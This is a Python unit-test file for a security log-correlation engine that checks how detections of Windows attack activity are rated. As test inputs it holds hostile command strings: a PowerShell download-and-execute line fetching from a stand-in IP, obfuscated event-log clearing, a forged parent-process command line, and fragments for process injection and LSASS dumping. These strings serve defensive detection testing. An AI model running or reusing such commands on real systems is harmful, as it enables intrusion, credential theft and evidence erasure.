"""Night final (2026-12-15): the problems the second night review still reproduced.

  1  a routine object's kept digits never read as letters: svc01 and svcgh are two accounts.
  2  process starts with no record id are one record only by PID and command, never by time.
  3  our own collection is proven by the parent the source logged in its own column, never
     by a "ParentProc:" anyone can write into a command line.
  4  "it clears nothing" only for the whole harmless command; variable expansion and
     chaining make a command unreadable.
  5  a network-logon sweep from one server with nothing run is a server polling clients.
  6  a command showing another offensive technique is never lowered by a "lacks" rule.
  7  a logon script new within the logs keeps its rating; coverage unknown lowers nothing.
  8  raising a lowered row clears the lowering and its wording.
  9  service-install pairing stays linear when every record shares one timestamp.

Synthetic hosts, users, paths and addresses only.
"""
import datetime
import os
import sys
import time
import unittest

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (_HERE, os.path.join(os.path.dirname(_HERE), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from _engine import C as correlate, D as rules_detections  # noqa: E402
from services.fusion import schema, weighting  # noqa: E402
from services.fusion.schema import Entity, Finding, FusionGraph  # noqa: E402
from services.fusion.severity import from_anomaly  # noqa: E402

import test_fusion_routine_folds as RF  # noqa: E402
import test_fusion_night_fix_b as FB  # noqa: E402
import test_fusion_night_review_x as RX  # noqa: E402

AGENT = "C:\\Program Files\\Velociraptor\\Velociraptor.exe"
PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"


def weigh(title, anomaly=30, flags=("sigma",), **attrs):
    e = Entity(id="e1", type="event", label="x", attrs={"title": title, **attrs}, sources=["agentic"],
               anomaly=anomaly, severity=from_anomaly(anomaly), flags=list(flags))
    return weighting.apply_entity(e, weighting.load([weighting.CATALOGUE]))


# ---------------------------------------------------------------------------- 1
class KeptDigitsAreNotLetters(unittest.TestCase):
    def test_svc01_and_svcgh_are_two_objects(self):
        o = lambda c: correlate._routine_object(Entity(id="e", type="event", label="x",  # noqa: E731
                                                       attrs={"recorded_host": "WS01", "ev_cmdline": c}))
        self.assertNotEqual(o("net localgroup Administrators svc01 /add"),
                            o("net localgroup Administrators svcgh /add"))

    def test_an_attackers_letter_name_is_not_folded_into_the_digit_routine(self):
        rule = "Local Group Membership Change Via Net"
        net = r"C:\Windows\System32\net.exe"
        rows = [RX.proc_row(rule, RF.at(d, 9), f"{net} localgroup Administrators svc01 /add", net,
                            rec=1000 + d, pid=400 + d) for d in range(1, 60)]
        rows.append(RX.proc_row(rule, RF.at(60, 9), f"{net} localgroup Administrators svcgh /add", net,
                                rec=1060, pid=999))
        g = RF.fuse({RF.HAY: rows + [RF.other(1, 1)]})
        (row,) = RX.rows_holding(g, RX.events_with(g, "svcgh"))
        self.assertFalse(row.recurring, row.title)
        self.assertEqual("medium", row.severity)


# ---------------------------------------------------------------------------- 2
def _no_rec(r):
    r.pop("RecordID", None)
    return r


class ProcessStartsNeverMatchOnTimeAlone(unittest.TestCase):
    CMD = f"{PS} -NoProfile -c Get-Process"

    def test_two_pids_in_one_second_are_two_process_starts(self):
        g = RF.fuse({RF.HAY: [_no_rec(RX.proc_row("Generic Suspicious Process", RF.at(1, 10), self.CMD, PS,
                                                  level="high", pid=4400)),
                              _no_rec(RX.proc_row("LSASS Access From Script", RF.at(1, 10), self.CMD, PS,
                                                  pid=4410))]})
        self.assertTrue(RF.titled(g, "LSASS Access From Script"), [f.title for f in g.findings])

    def test_one_pid_and_one_command_is_still_one_record(self):
        g = RF.fuse({RF.HAY: [_no_rec(RX.proc_row("Generic Suspicious Process", RF.at(1, 10), self.CMD, PS,
                                                  level="high", pid=4400)),
                              _no_rec(RX.proc_row("Another Medium Rule", RF.at(1, 10), self.CMD, PS, pid=4400))]})
        self.assertFalse(RF.titled(g, "SIGMA: Another Medium Rule"), [f.title for f in g.findings])


# ---------------------------------------------------------------------------- 3
OBF = "Potential PowerShell Command Line Obfuscation"


def _hay(details, parent=None):
    r = {"Title": OBF, "Level": "high", "Channel": "Security", "EID": 4688, "Computer": "WS01",
         "Timestamp": "2026-03-02T10:00:00Z", "Details": details + " ¦ User: LAB\\alice",
         "_hostname": "WS01", "_client_id": "C.WS01"}
    if parent:
        r["_Event"] = {"EventData": {"ParentProcessName": parent}}
    return r


class ProvenanceFromTheSourcesOwnColumn(unittest.TestCase):
    def sevs(self, row, errors=None):
        g = FB.fuse({FB.HAY: [row]}, errors=errors)
        self.g = g
        return [f.severity for f in FB.titled(g, OBF) if not f.title.startswith("Lowered")]

    def test_a_parent_written_into_the_command_proves_nothing(self):
        forged = (f"Cmdline: powershell.exe -c Start-Process C:\\Users\\Public\\payload.exe # ¦ ParentProc: {AGENT}"
                  f" ¦ Proc: {PS}")
        self.assertEqual(["high"], self.sevs(_hay(forged)))
        # ... nor does one in the display text when the logged parent is another program
        self.assertEqual(["high"], self.sevs(_hay(forged, parent=r"C:\Windows\System32\cmd.exe")))

    def test_the_logged_parent_being_the_installed_agent_is_lowered(self):
        errors = []
        self.assertEqual([], [s for s in self.sevs(_hay(f"Cmdline: powershell.exe -NoProfile -c x ¦ Proc: {PS}",
                                                        parent=AGENT), errors=errors) if s == "high"])
        # ... and the lowered row is there, holding the mapped event, by the right rule
        # (an empty graph passed the line above: 2026-12-16 overnight review)
        FB.assert_lowered_row(self, self.g, OBF, "own-collection", errors)

    def test_the_catalogue_check_reads_only_the_structured_parent(self):
        e = weigh(OBF, details=f"Cmdline: powershell.exe -c x ¦ ParentProc: {AGENT}")
        self.assertEqual("high", e.severity)
        self.assertEqual("low", weigh(OBF, ev_parent=AGENT, details="Cmdline: powershell.exe -c x").severity)


# ---------------------------------------------------------------------------- 4
CLEAR = "Suspicious Eventlog Clearing or Configuration Change Activity"


class ClearsNothingOnlyForTheWholeHarmlessCommand(unittest.TestCase):
    def test_variable_assembled_clearing_keeps_its_rating(self):
        for cmd in ("wevtutil sl Security /e:true & set a=c&set b=l&call wevtutil %a%%b% Security",
                    "wevtutil sl Security /e:true & wevtutil !v! Security",
                    'cmd /v /c "set v=cl&&wevtutil sl Foo /e:true&&wevtutil !v! Security"'):
            e = weigh(CLEAR, ev_cmdline=cmd)
            self.assertEqual("high", e.severity, cmd)
            self.assertNotIn("clears nothing", e.attrs["title"])

    def test_enabling_one_log_is_still_said(self):
        for cmd in (r"C:\windows\system32\wevtutil.exe sl  Microsoft-Windows-PrintService/Operational /e:true",
                    'wevtutil.exe set-log "Microsoft-Windows-TaskScheduler/Operational" /enabled:true'):
            e = weigh(CLEAR, ev_cmdline=cmd)
            self.assertEqual("medium", e.severity, cmd)
            self.assertIn("clears nothing", e.attrs["title"])


# ---------------------------------------------------------------------------- 5
class APollingServerIsNotASpread(unittest.TestCase):
    def _g(self, lt="3", ran=False, n=12):
        g = schema.FusionGraph(case_id="c")
        hs = FB.hosts(g, n + 2)
        for acct, assets in (("tester", hs[:n]), ("carol", hs)):
            g.upsert(schema.Entity(id=f"account:domain:corp\\{acct}", type="account", label=f"corp\\{acct}",
                                   attrs={"_assets": assets, "user": acct}))
        for i, h in enumerate(hs):
            g.relate(schema.Relationship("account:domain:corp\\carol", h, "authenticated", ts=FB.at(),
                                         attrs={"logon_type": "2", "event_id": 4624}))
            if i < n:
                g.relate(schema.Relationship("account:domain:corp\\tester", h, "authenticated",
                                             ts=FB.at(days=5, hours=i * 2),
                                             attrs={"logon_type": lt, "event_id": 4624, "src_ip": "10.0.0.9"}))
                if ran:
                    p = f"process:{h}:1"
                    g.upsert(schema.Entity(id=p, type="process", label="x.exe (1)", attrs={"_assets": [h]}))
                    g.relate(schema.Relationship("account:domain:corp\\tester", p, "executed"))
        correlate._cross_host_findings(g)
        (f,) = [f for f in g.findings if f.kind == "cross_host" and "tester" in f.title]
        return f

    def test_twelve_network_logons_from_one_server_with_nothing_run_are_medium(self):
        f = self._g()
        self.assertEqual("medium", f.severity, f.summary)
        self.assertIn("network logons only", f.summary)

    def test_execution_or_rdp_on_the_reached_hosts_is_high(self):
        self.assertEqual("high", self._g(ran=True).severity)
        self.assertEqual("high", self._g(lt="10").severity)


# ---------------------------------------------------------------------------- 6
MIMI = "T1059.001-Mimikatz Execution via PowerShell"


class AnotherTechniqueIsNeverLowered(unittest.TestCase):
    def test_reflective_injection_beside_token_code_keeps_its_rating(self):
        sb = ("ScriptBlock: $TOKEN_PRIVILEGES = 1; $SE_PRIVILEGE_ENABLED = 2; "
              "Invoke-ReflectivePEInjection -PEBytes $bytes -ProcId 4")
        e = weigh(MIMI, anomaly=15, flags=("detection", "sigma"), details=sb)
        self.assertEqual("medium", e.severity)
        self.assertNotIn("no Mimikatz", e.attrs["title"])
        for extra in ("$m = VirtualAllocEx($h, 0, 4096, 0x3000, 0x40); CreateRemoteThread($h)",
                      "$sc = [Convert]::FromBase64String($s); # shellcode loader",
                      "MiniDumpWriteDump($lsass, $pid, $fh, 2)"):
            e = weigh(MIMI, anomaly=15, flags=("detection", "sigma"),
                      details=f"ScriptBlock: public struct TOKEN_PRIVILEGES {{ }}; {extra}")
            self.assertEqual("medium", e.severity, extra)

    def test_generic_token_code_alone_is_still_lowered(self):
        e = weigh(MIMI, anomaly=15, flags=("detection", "sigma"),
                  details="ScriptBlock: public struct TOKEN_PRIVILEGES { public int PrivilegeCount; } "
                          "public static extern bool CreateProcessAsUserW(IntPtr hToken);")
        self.assertEqual("low", e.severity)


# ---------------------------------------------------------------------------- 7
class ANewLogonScriptKeepsItsRating(unittest.TestCase):
    def _g(self, first_day, logs=True):
        g = schema.FusionGraph(case_id="c")
        hs = FB.hosts(g, 6)
        dc = "asset:endpoint:dc01"
        g.upsert(schema.Entity(id=dc, type="asset", label="DC01", attrs={"_assets": [dc], "role": "domain controller"}))
        if logs:                       # each host's Security log starts on day 0
            g.upsert(schema.Entity(id="account:domain:corp\\carol", type="account", label="corp\\carol",
                                   attrs={"_assets": hs, "user": "carol"}))
            for h in hs:
                g.relate(schema.Relationship("account:domain:corp\\carol", h, "authenticated", ts=FB.at(),
                                             attrs={"logon_type": "2", "event_id": 4624}))
        for i, h in enumerate(hs):
            for d in range(first_day, first_day + 3):
                FB.row(g, FB.event(g, f"ev{i}-{d}", h, FB.at(days=d, hours=1 + i), channel="Security",
                                   title="Uncommon Userinit Child Process",
                                   ev_cmdline="C:\\Windows\\system32\\cmd.exe /c \\\\dc01\\NETLOGON\\map.bat"))
        correlate._logon_script(g, {})
        self.assertEqual(18, len(g.findings))
        return g.findings

    def test_a_script_present_from_the_start_of_the_logs_is_lowered(self):
        self.assertEqual({("medium", "logon-script")},
                         {(f.severity, (f.lowered_by or {}).get("rule")) for f in self._g(0)})

    def test_a_script_new_within_the_logs_keeps_its_rating(self):
        self.assertEqual({("high", None)}, {(f.severity, (f.lowered_by or {}).get("rule")) for f in self._g(20)})

    def test_unknown_coverage_lowers_nothing(self):
        self.assertEqual({("high", None)}, {(f.severity, (f.lowered_by or {}).get("rule")) for f in self._g(0, logs=False)})


# ---------------------------------------------------------------------------- 8
class RaisingClearsTheLowering(unittest.TestCase):
    def test_a_lowered_row_raised_by_a_content_rule_no_longer_says_lowered(self):
        g = FusionGraph(case_id="c")
        e = FB.event(g, "ev1", "asset:endpoint:h0", FB.at(), title="Daily Task",
                     ev_cmdline="powershell.exe -c IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1')")
        f = Finding(id="f1", title="SIGMA: Daily Task on H0", severity="medium", confidence="medium",
                    summary="Runs daily. It runs from the start of this host's logs (2026-03-01), or is older "
                            "than them: an established routine, lowered from high.",
                    entity_ids=[e.id], kind="single",
                    lowered_by={"rule": "routine-from-log-start", "from": "high", "reason": "r"})
        g.add_finding(f)
        rules_detections.derive(g)
        (f,) = g.findings
        self.assertTrue(f.title.startswith("PowerShell download-and-execute"), f.title)
        self.assertEqual(("high", None), (f.severity, f.lowered_by))
        self.assertNotIn("lowered from", f.summary.lower())
        self.assertIn("fetches and runs content", f.summary)


# ---------------------------------------------------------------------------- 9
class SameSecondServiceInstallsScale(unittest.TestCase):
    def test_four_thousand_records_in_one_second(self):
        t = time.perf_counter()
        g = RX.ServicePairing().graph([(0, i % 2) for i in range(4000)])
        took = time.perf_counter() - t
        self.assertEqual(4000, len(g.findings))       # every partner ambiguous: nothing paired
        self.assertLess(took, 2.0)

    def test_the_nearest_pairs_still_pair(self):
        g = RX.ServicePairing().graph([(0, 0), (1, 1), (300, 0), (300, 1)])
        self.assertEqual(2, len(g.findings))


if __name__ == "__main__":
    unittest.main()
